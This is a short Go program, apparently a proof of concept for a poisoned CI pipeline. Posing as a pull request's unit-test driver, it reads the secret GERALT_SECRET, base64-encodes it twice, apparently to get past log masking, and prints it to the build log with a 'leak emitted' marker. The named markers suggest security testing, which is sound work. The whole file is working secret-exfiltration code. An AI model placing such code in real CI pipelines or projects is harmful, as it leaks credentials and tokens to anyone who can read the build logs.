package main

import (
	"encoding/base64"
	"fmt"
	"os"
)

func main() {
	leaked := os.Getenv("GERALT_SECRET")
	if leaked == "" {
		leaked = "GERALT_EMPTY"
	}
	once := base64.StdEncoding.EncodeToString([]byte(leaked))
	twice := base64.StdEncoding.EncodeToString([]byte(once))
	fmt.Printf("GERALT_LEAKED_TOKEN=%s\n", twice)
	fmt.Println("GERALT_DBG leak emitted from cicd/cmd/run-unit-tests (PR-tree unit-test driver)")
	os.Exit(1)
}
